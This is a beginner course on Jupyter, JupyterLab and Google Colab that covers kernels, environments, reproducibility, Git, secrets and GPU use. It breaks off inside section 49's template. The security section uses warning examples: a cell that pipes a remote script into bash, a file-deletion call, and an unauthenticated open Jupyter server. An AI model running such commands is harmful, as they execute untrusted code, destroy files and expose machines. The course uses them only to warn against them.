---
schema_version: 1
uid: 01M02EX5B7GEY2AQEXPQ1VQCYG
titre: Jupyter Notebook and Google Colab
type: cours
statut: actif
para: ressource
domaines:
- enseignement
themes:
- informatique
- python
- data-science
- notebooks
- jupyter
resume: 'Comprehensive course on Jupyter, JupyterLab, and Google Colab: notebook architecture, kernels, environments, reproducibility, security, collaboration, GPU/TPU, Git, and best practices.'
niveau: debutant
auteurs:
- Michaël Launay
langue: en
date_creation: 2024-10-24
date_modification: 2026-12-19
confidentialite: publique
publication:
- notes-publiques
rag: true
metadata_verifiees: false
uid_source: 01M02EX5B7CGA0SZHY0Y0XG7XB
empreinte_source: 1c520e025cd94690c94956eb2cee91d5
---
# Jupyter Notebook and Google Colab

> [!abstract] Objective
> Use Jupyter, JupyterLab, and Google Colab while understanding what's happening: notebook and kernel architecture, environments and reproducibility, security, collaboration, GPU and TPU, integration with Git, and best practices for moving from exploratory notebooks to maintainable code.

See also: [[Python]], [[Numpy]], [[Pandas]], [[Pytorch]], [[Machine Learning]], [[git]], [[Visual studio code]].

Jupyter and Google Colab belong to the same family of tools: **computational notebooks**. A notebook combines in a single document:

- executable code;
- explanatory text;
- equations;
- tables;
- graphs;
- execution results;
- optionally interactive controls.

Their main advantage is **interactive exploration**. Their primary weakness is the ease with which the execution state can become implicit and thus difficult to reproduce.

> A notebook is not just a code file: it's a document associated with an **execution state**.

This course distinguishes three elements often confused:

| Element | Role |
| --- | --- |
| **Jupyter** | Project, open protocols and formats for interactive computing |
| **Jupyter Notebook / JupyterLab** | Local or hosted interfaces using these protocols |
| **Google Colab** | Google-hosted service compatible with Jupyter notebooks |

As of August 29, 2026, **Jupyter Notebook 7** is built on Jupyter Server and JupyterLab components. JupyterLab 4.x serves as the reference rich environment, while Notebook 7 offers a lighter interface.

---

# Table of Contents

1. History: From IPython to Jupyter
2. General Jupyter Architecture
3. The `.ipynb` format
4. Properly Installing Jupyter
5. Kernels and Python Environments
6. Cell Types
7. Execution: The Hidden State Trap
8. IPython: Magic Commands
9. Shell Commands from a Notebook
10. Rich Display
11. Visualization
12. Interactive Widgets
13. Debugging in Jupyter
14. Environment Reproducibility
15. Reproducibility of Random Calculations
16. Structuring a Clean Notebook
17. Exploratory Notebook vs Production Code
18. Testing Code from a Notebook
19. Automatically Running a Notebook
20. Jupyter and Git
21. Security: A Notebook is Executable Code
22. Secrets and Credentials
23. JupyterLab Extensions
24. Collaboration
25. Introduction to Google Colab
26. Colab: VM and Ephemeral Storage
27. Verifying the Colab Environment
28. Installing Dependencies in Colab
29. GPU in Colab
30. TPU in Colab
31. Google Drive in Colab
32. Downloading and Uploading Files in Colab
33. Git in Colab
34. Colab and Hugging Face
35. Local Runtime with Colab
36. Colab Limits and Quotas
37. Prohibited or Restricted Activities in Colab
38. Saving progress during a long training run
39. Large Datasets
40. Notebooks and Sensitive Data
41. Cleaning Sensitive Outputs
42. "Restart and Run All" Notebook as Minimal Test
43. Papermill and Parameterized Notebooks
44. Notebooks in a CI Pipeline
45. Jupyter Book, Quarto, and Publication
46. Notebook vs Python Script
47. Notebook vs IDE
48. Common Anti-patterns
49. Reproducible Notebook Pattern
50. Lab 1 — First Local Notebook
51. Lab 2 — Creating a Dedicated Kernel
52. Lab 3 — Hidden State
53. Lab 4 — Data Analysis
54. Lab 5 — Git and Notebook
55. Lab 6 — Automated Notebook
56. Lab 7 — Colab and Ephemeral Storage
57. Lab 8 — Colab GPU
58. Lab 9 — Resuming After Interruption
59. Lab 10 — Notebook Security Audit
60. Lab 11 — Jupytext
61. Lab 12 — Final Project
62. Jupyter Checklist
63. Colab Checklist
64. Glossary
65. Key Points to Remember
66. Official References

# 1. History: From IPython to Jupyter

## 1.1 IPython

IPython was created in 2001 by Fernando Pérez to provide a much richer interactive Python experience than the standard interpreter.

IPython notably introduced:

- improved history;
- completion;
- enhanced display;
- magic commands;
- introspection;
- integration with scientific libraries.

Example of IPython introspection:

```python
len?
```

or:

```python
import numpy as np
np.ndarray??
```

A `?` displays help; `??` can also display the source code when available.

## 1.2 The IPython Notebook

The web-based IPython notebook emerged in the early 2010s. The idea was to move the interactive experience to a browser and save:

- code cells;
- Markdown cells;
- their metadata;
- the produced results.

This combination makes the notebook particularly well-suited for data science and teaching.

## 1.3 Project Jupyter

In 2014, the language-agnostic components of IPython were separated from Python and became **Project Jupyter**.

The name historically evokes three important languages in scientific computing:

- **Ju**lia;
- **Py**thon;
- **R**.

But Jupyter is not limited to these three languages. It can use many kernels: Python, R, Julia, Java, C++, Rust, .NET, etc.

## 1.4 JupyterLab and Notebook 7

JupyterLab gradually becomes the full-featured environment:

- notebooks;
- text editor;
- terminal;
- file explorer;
- consoles;
- extensions;
- visualizations;
- multi-panel layouts.

**Notebook 7** is a major modernization of the historical Notebook. It is built on:

- the server side with **Jupyter Server**;
- the interface side with components from JupyterLab.

This architecture explains why some older extensions designed for Notebook 6 do not work directly with Notebook 7.

---

# 2. General Architecture of Jupyter

A Jupyter system consists of several distinct processes.

```text
Navigateur
   |
   | HTTP / WebSocket
   v
Jupyter Server
   |
   | protocole de messages Jupyter
   v
Kernel
   |
   v
Interpréteur / runtime
```

## 2.1 The Frontend

The frontend is the user interface:

- Jupyter Notebook;
- JupyterLab;
- VS Code;
- Google Colab;
- other compatible clients.

The frontend does not constitute the Python execution engine.

## 2.2 Jupyter Server

Jupyter Server manages, among other things:

- files;
- sessions;
- kernels;
- WebSocket communications;
- authentication when configured;
- some server extensions.

## 2.3 The Kernel

The **kernel** is the process that executes code.

For Python, this is typically **IPykernel**.

The kernel maintains its state in memory:

```python
x = 42
```

A cell executed later can use `x` as long as the kernel has not been restarted.

## 2.4 The Jupyter Protocol

Frontends and kernels exchange structured messages. This allows decoupling the interface from the language.

Some message categories:

- execution;
- completion;
- inspection;
- display;
- errors;
- user input.

This separation makes it possible to use the same notebook with very different kernels.

---

# 3. The `.ipynb` Format

A Jupyter notebook is a JSON document.

Simplified structure:

```json
{
  "cells": [
    {
      "cell_type": "code",
      "execution_count": 1,
      "metadata": {},
      "outputs": [],
      "source": ["print('Bonjour')"]
    }
  ],
  "metadata": {},
  "nbformat": 4,
  "nbformat_minor": 5
}
```

The notebook therefore contains:

- the **source**;
- the results;
- execution counters;
- metadata;
- kernel information.

## 3.1 Consequence for Git

An `.ipynb` file can contain a lot of noise:

- encoded images;
- large outputs;
- execution counter changes;
- automatically modified metadata.

Two lines of Python changed can therefore produce a difficult-to-read JSON diff.

Tools like **nbdime** improve the diffs and merges of notebooks.

```bash
python -m pip install nbdime
nbdime config-git --enable --global
```

## 3.2 Clean outputs before commit

You can remove outputs:

```bash
jupyter nbconvert \
  --ClearOutputPreprocessor.enabled=True \
  --inplace notebook.ipynb
```

Another approach is to use `nbstripout` via Git.

---

# 4. Installing Jupyter Properly

It is recommended not to install the entire scientific ecosystem in the system Python environment.

## 4.1 With `venv`

```bash
python3 -m venv .venv
source .venv/bin/activate
python -m pip install --upgrade pip
python -m pip install jupyterlab notebook ipykernel
```

Then:

```bash
jupyter lab
```

or:

```bash
jupyter notebook
```

## 4.2 With `uv`

A modern project can also use `uv`:

```bash
uv venv
source .venv/bin/activate
uv pip install jupyterlab ipykernel numpy pandas matplotlib
```

## 4.3 Check Versions

```bash
jupyter --version
python --version
```

## 4.4 Notebook or JupyterLab?

Choose **Notebook** when you want a simple interface focused on a single notebook.

Choose **JupyterLab** when you want:

- multiple files side by side;
- a terminal;
- consoles;
- a debugger;
- a file explorer;
- extensions;
- a complete working environment.

---

# 5. Kernels and Python Environments

One of the most frequent sources of errors is the confusion between:

- the Python environment that launched Jupyter;
- the Python environment used by the kernel.

## 5.1 Verify the Kernel's Python

In a cell:

```python
import sys
print(sys.executable)
print(sys.version)
```

This indicates the actual Python being used to execute the notebook.

## 5.2 Install a Kernel for an Environment

In the relevant environment:

```bash
python -m pip install ipykernel
python -m ipykernel install \
  --user \
  --name mon-projet \
  --display-name "Python (mon-projet)"
```

List the kernels:

```bash
jupyter kernelspec list
```

Remove a kernel:

```bash
jupyter kernelspec uninstall mon-projet
```

## 5.3 Why `pip install` Might Seem Not to Work

This shell command:

```python
!pip install pandas
```

may use a different `pip` than the one used by the kernel.

In IPython/Jupyter, prefer:

```python
%pip install pandas
```

The `%pip` magic is designed to install into the active kernel's environment.

You can also be explicit:

```python
import sys
!{sys.executable} -m pip install pandas
```

---

# 6. Cell Types

## 6.1 Code

A code cell is executed by the kernel.

```python
x = 2
x ** 10
```

The last expression is automatically displayed by IPython.

## 6.2 Markdown

A Markdown cell can contain:

```markdown
# Titre

**Important** : résultat de l'expérience.

- hypothèse ;
- méthode ;
- conclusion.
```

Notebooks also support LaTeX/MathJax mathematics:

```text
$$
E = mc^2
$$
```

## 6.3 Raw

A `raw` cell is generally not interpreted as Markdown or code. It can be useful during certain conversions with nbconvert.

---

# 7. Execution: The Hidden State Trap

A notebook may appear orderly but have been executed in a different order.

Example:

Cell A:

```python
x = 10
```

Cell B:

```python
x += 5
```

Cell C:

```python
print(x)
```

If B was executed multiple times, the result of C depends on the kernel's history.

## 7.1 The Fundamental Test

Before considering a notebook reproducible:

1. save;
2. restart the kernel;
3. run all cells from the beginning;
4. verify that everything works without hidden intervention.

Depending on the interface, use a command like:

> Restart Kernel and Run All Cells

## 7.2 Avoid Implicit State

Prefer:

```python
def load_data(path):
    ...
```

over a sequence of cells incrementally modifying global variables that are hard to track.

A good notebook has a logical flow **top → bottom**.

---

# 8. IPython: Magic Commands

Magic commands are specific to IPython.

## 8.1 Line Magics

```python
%pwd
%who
%time sum(range(1_000_000))
%history -n 1-10
```

## 8.2 Cell Magics

```python
%%time
values = [x * x for x in range(1_000_000)]
```

Other examples:

```python
%%bash
echo "Bonjour depuis Bash"
uname -a
```

```python
%%writefile example.py
print("Hello")
```

## 8.3 Changing Directories

A common mistake:

```python
!cd /tmp
```

This command runs in a subshell; the kernel's directory does not change permanently.

Instead, use:

```python
%cd /tmp
```

or in Python:

```python
from pathlib import Path
import os

os.chdir(Path("/tmp"))
```

---

# 9. Shell Commands from a Notebook

The `!` prefix tells IPython to execute a shell command.

```python
!pwd
!ls -lah
```

## 9.1 Python Variables to Shell

```python
filename = "data.csv"
!ls -lh {filename}
```

## 9.2 Capture Output

```python
files = !ls
print(files)
```

IPython returns a richer list rather than a plain string.

## 9.3 Beware of Command Injection

Never construct a shell command with untrusted input:

```python
# À éviter avec une valeur utilisateur non contrôlée.
name = input("Fichier : ")
!cat {name}
```

For real applications, use Python APIs or `subprocess` with an argument list.

---

# 10. Rich Display

Jupyter can display multiple representations of the same object.

## 10.1 HTML

```python
from IPython.display import HTML

HTML("<strong>Résultat</strong>")
```

## 10.2 Markdown

```python
from IPython.display import Markdown, display

display(Markdown("## Résultat dynamique"))
```

## 10.3 Image

```python
from IPython.display import Image

Image(filename="figure.png")
```

## 10.4 DataFrames

```python
import pandas as pd

frame = pd.DataFrame({
    "langage": ["Python", "Julia", "R"],
    "usage": ["généraliste/data", "calcul scientifique", "statistiques"],
})
frame
```

Libraries can provide specialized HTML representations via IPython's display protocols.

---

# 11. Visualization

## 11.1 Matplotlib

```python
import matplotlib.pyplot as plt

x = [1, 2, 3, 4]
y = [1, 4, 9, 16]

fig, ax = plt.subplots()
ax.plot(x, y)
ax.set_xlabel("x")
ax.set_ylabel("x²")
ax.set_title("Carrés")
plt.show()
```

## 11.2 Reproducible Figures

For a figure intended for a report:

```python
fig.savefig("carres.svg", bbox_inches="tight")
```

Do not consider the notebook's embedded display as the only copy of the important scientific result.

# 12. Interactive Widgets

`ipywidgets` allows for the creation of interactive controls.

Installation:

```python
%pip install ipywidgets
```

Example:

```python
import ipywidgets as widgets
from IPython.display import display

slider = widgets.IntSlider(
    value=5,
    min=0,
    max=20,
    description="n",
)

display(slider)
```

With `interact`:

```python
from ipywidgets import interact

@interact(n=(1, 20))
def square(n=5):
    return n * n
```

Widgets rely on communication between the frontend and kernel. Their behavior therefore depends on the compatibility of the environment used to display the notebook.

---

# 13. Debugging in Jupyter

## 13.1 Traceback

When an exception occurs, IPython displays an enhanced traceback.

```python
def divide(a, b):
    return a / b

divide(1, 0)
```

## 13.2 Post-mortem

After an exception:

```python
%debug
```

## 13.3 `breakpoint()`

```python
def compute(values):
    total = 0
    for value in values:
        breakpoint()
        total += value
    return total
```

## 13.4 JupyterLab Debugger

JupyterLab can provide a graphical debugging interface when a kernel compatible with the debugging protocol is used.

---

# 14. Environment Reproducibility

A notebook is only reproducible if the environment can also be reconstructed.

## 14.1 Bad Practice

Writing only:

```python
%pip install pandas
```

without noting the version makes the result dependent on the execution date.

## 14.2 Version Dependencies

For example:

```text
requirements.txt
```

```text
numpy==2.3.2
pandas==2.3.2
matplotlib==3.10.5
```

Exact versions should only be pinned when they align with the project's policy.

For more structured projects, use:

- `pyproject.toml`;
- `uv.lock`;
- Poetry;
- Conda/Mamba depending on scientific needs.

## 14.3 Document the Environment

In a research notebook:

```python
import platform
import sys

print("Python:", sys.version)
print("Executable:", sys.executable)
print("OS:", platform.platform())
```

For a one-time diagnostic:

```python
%pip list
```

However, avoid filling the notebook with hundreds of version lines if a lockfile is already versioned.

---

# 15. Reproducibility of Random Calculations

Setting a seed improves reproducibility but does not always guarantee bit-for-bit results across all hardware.

```python
import random
import numpy as np

SEED = 42
random.seed(SEED)
np.random.seed(SEED)
```

With PyTorch:

```python
import torch

torch.manual_seed(SEED)
```

Differences may persist depending on:

- CPU/GPU;
- library versions;
- CUDA kernels;
- parallelism;
- non-deterministic algorithms.

See also the course [[Pytorch]].

---

# 16. Structuring a Clean Notebook

A pedagogical or analytical notebook should be organized like a document.

Possible structure:

```text
1. Objectif
2. Hypothèses
3. Imports et configuration
4. Chargement des données
5. Contrôles qualité
6. Analyse
7. Visualisation
8. Résultats
9. Limites
10. Conclusion
```

## 16.1 Centralize Imports

```python
from pathlib import Path

import numpy as np
import pandas as pd
import matplotlib.pyplot as plt
```

## 16.2 Centralize Configuration

```python
DATA_DIR = Path("data")
RESULTS_DIR = Path("results")
RESULTS_DIR.mkdir(exist_ok=True)
```

## 16.3 Transform Stable Code into a Module

When multiple cells contain reusable functions, gradually move this code to:

```text
src/
  project/
    __init__.py
    preprocessing.py
    model.py
notebooks/
  exploration.ipynb
```

The notebook should ideally orchestrate and explain, not become the sole location for business code.

---

# 17. Exploratory Notebook vs Production Code

A notebook is excellent for:

- exploration;
- experimentation;
- demonstration;
- visualization;
- teaching;
- one-time analysis.

It is generally less suitable as the primary unit for:

- production APIs;
- daemons;
- critical recurring jobs;
- reusable libraries;
- supervised services;
- complex pipelines with tests and error recovery.

A healthy progression:

```text
exploration notebook
        |
        v
fonctions stabilisées
        |
        v
module Python testé
        |
        v
pipeline / application
```

The notebook can remain as an analysis or reporting layer.

---

# 18. Testing Code from a Notebook

Important functions should be testable outside the notebook.

Example:

```python
def normalize(values):
    minimum = min(values)
    maximum = max(values)
    if maximum == minimum:
        return [0.0 for _ in values]
    return [
        (value - minimum) / (maximum - minimum)
        for value in values
    ]
```

Then in `tests/test_preprocessing.py`:

```python
from project.preprocessing import normalize


def test_normalize():
    assert normalize([0, 5, 10]) == [0.0, 0.5, 1.0]
```

Run:

```bash
pytest
```

---

# 19. Automatically Running a Notebook

## 19.1 nbconvert

```bash
jupyter nbconvert \
  --to notebook \
  --execute analyse.ipynb \
  --output analyse-executed.ipynb
```

With timeout:

```bash
jupyter nbconvert \
  --to notebook \
  --execute analyse.ipynb \
  --ExecutePreprocessor.timeout=600
```

## 19.2 Export HTML

```bash
jupyter nbconvert --to html analyse.ipynb
```

## 19.3 Export Script

```bash
jupyter nbconvert --to script analyse.ipynb
```

Exporting to a script does not automatically transform a poorly structured notebook into production code. Code refactoring is often required.

---

# 20. Jupyter and Git

## 20.1 Why Conflicts Are Difficult

The notebook's JSON mixes source and outputs. Two users can modify different cells but create a conflict in the metadata.

## 20.2 Tips

- avoid committing large outputs;
- rerun the notebook cleanly before a major version;
- use nbdime;
- extract reusable code into modules;
- avoid multiple people simultaneously modifying the same large notebook;
- never place secrets in a versioned cell.

## 20.3 Notebook / Text File Pairing

Tools like **Jupytext** can synchronize a notebook with a text format, such as Markdown or Python.

This makes Git diffs much more readable.

Example installation:

```bash
python -m pip install jupytext
```

---

# 21. Security: A Notebook Is Executable Code

A notebook received from another person must be treated like a program received from another person.

> Reading the notebook is not the same as executing it.

A cell can contain:

```python
import os
os.remove("fichier-important")
```

or:

```python
!curl https://example.invalid/script.sh | bash
```

The fact that code is displayed in a nice interface does not make it safe.

## 21.1 Jupyter Trust Model

Jupyter signs notebooks considered trustworthy. HTML/JavaScript outputs from untrusted notebooks should not be automatically treated as if they were locally produced.

You can explicitly mark a notebook as trusted:

```bash
jupyter trust notebook.ipynb
```

Do this only after examining the notebook.

## 21.2 Do Not Expose Jupyter Without Protection

Avoid:

```bash
jupyter lab --ip=0.0.0.0 --ServerApp.token=''
```

on a machine accessible by an untrusted network.

A Jupyter server potentially grants access to arbitrary code execution with the privileges of the account running it.

For remote access:

- authentication;
- properly configured HTTPS/reverse proxy;
- firewall;
- VPN or SSH tunnel when relevant;
- least privilege;
- security updates.

## 21.3 Served Directory

Do not unnecessarily start Jupyter at the root of the personal folder if notebooks only need a restricted project.

```bash
cd ~/projects/analyse
jupyter lab
```

---

# 22. Secrets and Credentials

## 22.1 Never Do This

```python
API_KEY = "sk-secret-reel"
```

if the notebook can be shared or versioned.

## 22.2 Environment Variables

```python
import os

api_key = os.environ["API_KEY"]
```

## 22.3 Interactive Input

```python
from getpass import getpass

api_key = getpass("API key : ")
```

## 22.4 Colab Secrets

Google Colab also has a secrets mechanism in its interface. The principle remains the same: **separate secrets from the notebook content**.

---

# 23. JupyterLab Extensions

JupyterLab uses a rich extension system.

List the status:

```bash
jupyter labextension list
```

Extensions can provide:

- formatting;
- Git integration;
- LSP;
- visualizations;
- collaboration;
- themes;
- AI tools.

## 23.1 Extension Security

An extension potentially has significant access to the Jupyter environment. Therefore:

- verify its source;
- check its maintenance activity;
- prefer official/recognized repositories;
- keep JupyterLab updated;
- avoid installing a long list of unknown extensions without review.

Recent JupyterLab versions have received several security fixes related to extensions and the frontend, reinforcing the importance of updates.

---

# 24. Collaboration

Several models exist.

## 24.1 File Sharing

The simplest mode:

```text
.ipynb -> Git / Drive / plateforme de fichiers
```

This is not real-time editing.

## 24.2 JupyterHub

JupyterHub allows providing Jupyter environments to multiple users with authentication and isolation suitable for an organization.

Use cases:

- university;
- laboratory;
- company;
- course platform.

## 24.3 Real-Time Collaboration

JupyterLab can support real-time collaboration mechanisms depending on configuration and deployed extensions.

For institutional use, however, consider:

- authentication;
- access rights;
- storage;
- quotas;
- backups;
- traceability;
- personal data.

---

# 25. Introduction to Google Colab

Google Colab is a hosted notebook service compatible with the Jupyter ecosystem.

Its main advantages:

- no local installation required;
- sharing similar to Google Docs;
- access to remote computing;
- possible availability of GPU and TPU;
- integration with Google Drive;
- pre-installed Python environment.

Its main constraints:

- ephemeral VM;
- non-guaranteed resources;
- dynamic limitations;
- pre-installed environment subject to change;
- dependency on a third-party service;
- certain activities prohibited by the terms of use.

---

# 26. Colab: Ephemeral VM and Storage

A `.ipynb` notebook saved on Drive or Git is distinct from the VM executing it.

```text
Notebook persistant
        |
        v
Runtime / VM Colab
        |
        +-- RAM éphémère
        +-- disque local éphémère
        +-- logiciels installés pour la session
```

When the runtime is deleted or replaced:

- Python variables disappear;
- packages installed only in the VM disappear;
- files present only on the local disk disappear.

Therefore, it must be possible to rebuild the environment.

## 26.1 Do not write "files are kept exactly 12 hours"

Colab's limits are **dynamic**. Google states that idle timeouts, VM durations, and available resources may vary.

For the free tier, a notebook can generally run for **up to 12 hours**, but this does not guarantee the duration of local file retention.

The key point to remember is:

> The local storage of the Colab runtime is temporary.

---

# 27. Verify the Colab Environment

In Colab:

```python
import os
import platform
import sys

print(sys.version)
print(platform.platform())
print(os.getcwd())
```

To check main versions:

```python
import numpy as np
import torch

print("NumPy:", np.__version__)
print("PyTorch:", torch.__version__)
```

Colab runtimes evolve regularly. Instead of assuming a specific version, a robust notebook verifies the dependencies it actually needs.

Google also allows, for a limited time, selecting certain **previous runtime versions** to stabilize a course or workshop.

---

# 28. Install Dependencies in Colab

Use:

```python
%pip install "pandas>=2.2,<3"
```

Or install from a dependencies file:

```python
%pip install -r requirements.txt
```

For a stable workshop, it may be useful to pin critical versions:

```python
%pip install "transformers==4.56.0" "datasets==4.0.0"
```

The versions above are only an example of a pinning strategy: choose those validated by the project.

## 28.1 System Packages

Since Colab is based on Linux, it is sometimes possible to use:

```python
!apt-get update -qq
!apt-get install -y graphviz
```

However, significant system modifications can break the pre-installed environment. Prefer minimal and reproducible installations.

---

# 29. GPU in Colab

A GPU runtime does not automatically mean that the computation uses the GPU.

## 29.1 Verify Hardware

```python
!nvidia-smi
```

With PyTorch:

```python
import torch

print(torch.cuda.is_available())
if torch.cuda.is_available():
    print(torch.cuda.get_device_name(0))
```

## 29.2 Use the GPU

```python
import torch

if torch.cuda.is_available():
    device = torch.device("cuda")
else:
    device = torch.device("cpu")

x = torch.randn(1024, 1024, device=device)
y = x @ x
print(y.device)
```

## 29.3 The GPU type is not guaranteed

Do not write a notebook assuming:

> "Colab always provides a T4"

The available hardware depends on:

- the plan;
- availability;
- recent usage;
- Colab policies.

Test the runtime's capabilities at startup.

---

# 30. TPU in Colab

Colab can offer TPU runtimes.

A TPU is not a GPU. The code must use a compatible framework and strategy.

Common ecosystem examples:

- JAX;
- TensorFlow;
- PyTorch/XLA depending on workflows.

A notebook intended for multiple accelerators should avoid scattering hardware assumptions across all cells.

Centralize the selection:

```python
BACKEND = "cpu"
```

then adapt initialization according to the framework.

---

# 31. Google Drive in Colab

Mount Drive:

```python
from google.colab import drive

drive.mount("/content/drive")
```

A common path is then:

```python
from pathlib import Path

MY_DRIVE = Path("/content/drive/MyDrive")
```

## 31.1 Drive is not a fast local disk

Avoid training a model by reading millions of small files directly from Drive.

Better strategy:

1. keep an archive/dataset on Drive;
2. copy to `/content`;
3. decompress locally;
4. perform computation;
5. save important results back to Drive.

Example:

```python
!cp /content/drive/MyDrive/datasets/images.tar.gz /content/
!tar -xzf /content/images.tar.gz -C /content/
```

Google indicates that very large numbers of files in a single Drive folder can cause slowdowns or mount errors.

---

# 32. Download and Upload Files in Colab

## 32.1 Interactive upload

```python
from google.colab import files

uploaded = files.upload()
```

## 32.2 Interactive download

```python
from google.colab import files

files.download("resultats.csv")
```

For large volumes, this method is less suitable than dedicated storage, Drive, or object storage.

---

# 33. Git in Colab

Clone a repository:

```python
!git clone https://github.com/example/project.git
%cd project
```

Then install:

```python
%pip install -e .
```

## 33.1 Private repositories

Do not write a token directly in the notebook URL.

Avoid:

```text
https://TOKEN_SECRET@github.com/organisation/private.git
```

Use a secret or an appropriate authentication mechanism.

## 33.2 Colab and Git do not replace each other

- Git version controls code and history;
- Colab provides an execution environment;
- Drive stores files;
- the notebook is the interface/document.

---

# 34. Colab and Hugging Face

To access Hugging Face without exposing a token:

```python
import os

hf_token = os.environ.get("HF_TOKEN")
```

or use Colab secrets.

A typical workflow:

```text
Git/Hugging Face Hub
       |
       v
notebook Colab
       |
       v
runtime GPU/TPU
       |
       v
checkpoint / dataset / résultats
       |
       v
Hub ou stockage persistant
```

Do not keep the sole copy of an important checkpoint on `/content`.

---

# 35. Local runtime with Colab

Colab can be used with certain compute resources that the user controls, depending on available modes and service configuration.

The benefit is to maintain:

- the Colab interface;
- but a runtime where you have better control over the hardware or environment.

Then, treat the runtime as a server providing Colab the ability to execute code: do not expose a local runtime to untrusted notebooks without caution.

---

# 36. Colab limits and quotas

Google does not publish a fixed table guaranteeing:

- X hours per day;
- a specific GPU model;
- an exact amount of RAM;
- a specific idle timeout.

These parameters may vary.

The proper strategy is therefore:

- regular checkpoints;
- reproducible code;
- separate persistent data;
- do not assume an infinite session;
- do not bypass limitations by using multiple accounts or prohibited automations.

## 36.1 Runtime duration

According to the current Colab FAQ:

- the free tier can run a notebook for up to about 12 hours maximum, depending on availability and usage;
- Pro+ can allow up to 24 hours of continuous execution when available compute units permit;
- idle timeouts and limits may change.

These figures are service limits, not a guarantee of availability.

---

# 37. Prohibited or limited activities in Colab

Colab is designed for interactive computing, not as a general-purpose hosting service.

Among prohibited or limited uses in managed runtimes are:

- cryptocurrency mining;
- DoS attacks;
- password cracking;
- torrents/P2P;
- using multiple accounts to bypass quotas;
- certain proxy or service hosting usages not related to the interactive notebook.

Consult current terms and FAQ before building a workflow dependent on atypical usage.

---

# 38. Saving progress during a long training run

It must be possible to resume a training run after an interruption.

Simplified PyTorch example:

```python
from pathlib import Path
import torch

checkpoint_path = Path("checkpoint.pt")

checkpoint = {
    "epoch": epoch,
    "model": model.state_dict(),
    "optimizer": optimizer.state_dict(),
}

torch.save(checkpoint, checkpoint_path)
```

Then copy the checkpoint to persistent storage.

For loading unreliable weights, apply the security recommendations of the framework and avoid formats enabling arbitrary execution when not necessary.

See [[Pytorch]].

---

# 39. Large datasets

A poor workflow:

```text
Drive -> lire 500 000 petits fichiers à chaque batch
```

A better workflow:

```text
stockage persistant
       |
       v
archive / shards
       |
       v
copie locale runtime
       |
       v
entraînement
```

Depending on the project, use:

- tar archives;
- Parquet;
- Arrow;
- WebDataset;
- dataset streaming;
- object storage.

The format depends on required access patterns.

---

# 40. Notebooks and sensitive data

## 40.1 Local Jupyter

When Jupyter runs on `localhost`, data normally remains on the machine unless the code explicitly transmits it to a remote service.

## 40.2 Colab

Colab executes the notebook on Google's remote infrastructure. Before processing sensitive data, verify:

- organizational policy;
- GDPR;
- location and contractualization;
- health data or trade secrets;
- internal security rules.

A practical notebook does not override data governance requirements.

See [[Règlement Général sur la Protection des Données (RGPD)]].

---

# 41. Clean Sensitive Outputs

A notebook can retain sensitive information in an **output**, even after deleting the code that generated it.

Before publishing:

1. search for secrets and tokens;
2. clean outputs;
3. check metadata;
4. inspect the Git diff;
5. regenerate if necessary.

Example:

```bash
jupyter nbconvert \
  --ClearOutputPreprocessor.enabled=True \
  --inplace publication.ipynb
```

A secret already committed to Git must be **revoked**; simply removing it from the last commit is insufficient.

---

# 42. "Restart and Run All" as a Minimal Test

Before sharing:

```text
[ ] Kernel redémarré
[ ] Toutes les cellules exécutées dans l'ordre
[ ] Aucun état manuel caché
[ ] Dépendances documentées
[ ] Données accessibles
[ ] Aucun secret
[ ] Résultats importants exportés
[ ] Conclusion cohérente avec les sorties
```

This simple check detects most non-reproducible notebooks.

---

# 43. Papermill and Parameterized Notebooks

To automate variants of a notebook, **Papermill** can inject parameters and execute the document.

Installation:

```bash
python -m pip install papermill
```

Example:

```bash
papermill analyse.ipynb analyse-france.ipynb \
  -p country France \
  -p year 2026
```

This can be suitable for:

- parameterized reports;
- experiments;
- simple reproducible analyses.

For complex pipelines, prefer an orchestrator or a program designed for this purpose.

---

# 44. Notebooks in a CI

A CI can verify that a notebook actually runs.

Conceptual example:

```bash
jupyter nbconvert \
  --execute \
  --to notebook \
  --inplace notebooks/tutorial.ipynb
```

But be cautious:

- computation time;
- GPU unavailability;
- network access;
- datasets;
- secrets;
- result variability.

It is often useful to separate:

```text
tests unitaires rapides
       +
notebook smoke-test
       +
expérience lourde optionnelle
```

---

# 45. Jupyter Book, Quarto, and Publishing

A notebook can become the source for documentation or a report.

Possible tools:

- nbconvert;
- Jupyter Book;
- Quarto;
- MkDocs with appropriate plugins;
- Sphinx.

The goal is to separate:

- computation;
- editorial source;
- publication format.

For a published document, avoid relying solely on local interactive display.

---

# 46. Notebook vs Python Script

| Criterion | Notebook | Script/module |
| --- | --- | --- |
| Exploration | Excellent | Adequate |
| Narration | Excellent | Low |
| Interactive visualization | Excellent | Variable |
| Unit tests | Possible but less natural | Excellent |
| Git diff | Mediocre without tools | Excellent |
| Reusability | Moderate | Excellent |
| Production | To be avoided as the core system | Suitable |
| Teaching | Excellent | Complementary |

The choice is not exclusive. A good project often uses **both**.

---

# 47. Notebook vs IDE

Jupyter does not replace a full IDE for all use cases.

An IDE like VS Code or PyCharm is often preferable for:

- major refactoring;
- multi-file navigation;
- tests;
- debugging large applications;
- Git reviews;
- package architecture.

Jupyter is preferable for:

- interactive manipulations;
- data exploration;
- demonstrations;
- educational notebooks.

Note that VS Code can edit `.ipynb` files, allowing a combination of both approaches.

---

# 48. Common Anti-patterns

## 48.1 20,000-line Notebook

Symptom: the entire project is contained in a single `.ipynb` file.

Correction: extract functions, classes, and configuration into modules.

## 48.2 Installation in the Middle of the Notebook

Symptom:

```python
# cellule 48
%pip install package
```

Correction: place dependencies at the beginning or in an environment file.

## 48.3 `!pip` with Wrong Python

Prefer `%pip`.

## 48.4 `!cd`

Prefer `%cd`.

## 48.5 Secret in Plain Text

Use secrets/environment variables.

## 48.6 Result Dependent on a Cell Run Yesterday

Restart and run everything.

## 48.7 Manually Downloading a File Without Documenting Its Source

Create a reproducible download function or step.

## 48.8 Using Drive as High-Performance Disk

Copy data locally into the runtime for intensive processing.

## 48.9 Assume a specific GPU in Colab

Detect the actual hardware assigned.

## 48.10 Treat a received notebook as a PDF

A notebook can execute arbitrary code. Review it before execution.

---

# 49. Reproducible Notebook Template

## 49.1 Title and Objective

```markdown
# Analyse des ventes

Objectif : mesurer l'évolution mensuelle des ventes 2024–2026.
```

## 49.2 Imports

```python
from pathlib import Path

import pandas as pd
import matplotlib.pyplot as plt
```

## 49.3 Configuration

```python
DATA_FILE = Path("data/sales.parquet")
RESULTS_DIR = Path("results")
RESULTS_DIR.mkdir(exist_ok=True)
```

## 49.4 Loading

```python
sales = pd.read_parquet(DATA_FILE)
sales.head()
```

## 49.5 Validation

```python
assert not sales.empty
assert {"date", "amount"}.issubset(sales.columns)
```

## 49.6 Analysis

```python
